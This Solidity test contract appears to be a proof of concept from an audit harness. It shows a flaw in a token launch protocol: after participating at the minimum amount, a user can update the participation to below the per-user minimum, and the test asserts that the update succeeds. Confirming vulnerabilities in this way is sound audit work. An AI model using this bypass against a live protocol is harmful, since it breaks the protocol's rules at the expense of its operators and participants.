// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Types.sol";

contract Exploit_184_L09_r1 is ExhibitHarness {
    address internal attacker = address(0xA11CE);

    function exploit() internal override {
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);

        LaunchGroupSettings memory settings = _setupLaunchGroup();
        uint256 minAmount = settings.minTokenAmountPerUser;

        vm.prank(admin.addr);
        currency.transfer(attacker, minAmount);

        bytes32 userId = keccak256("attacker-user");
        bytes32 p1 = keccak256("attacker-p1");
        bytes32 p2 = keccak256("attacker-p2");

        _participate(attacker, p1, userId, minAmount);

        bool ok = _tryUpdate(attacker, p1, p2, userId, minAmount - 1);
        assertTrue(ok, "update below min should have succeeded if vulnerable");
        assertEq(launch.getUserTokensByLaunchGroup(testLaunchGroupId, userId), minAmount - 1);
    }

    function _participate(address user, bytes32 pid, bytes32 userId, uint256 amount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: userId,
            userAddress: user,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user);
        currency.approve(address(launch), amount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _tryUpdate(address user, bytes32 prevId, bytes32 newId, bytes32 userId, uint256 newAmount)
        private
        returns (bool ok)
    {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: user,
            tokenAmount: newAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(user);
        try launch.updateParticipation(req, sig) {
            ok = true;
        } catch {
            ok = false;
        }
    }
}
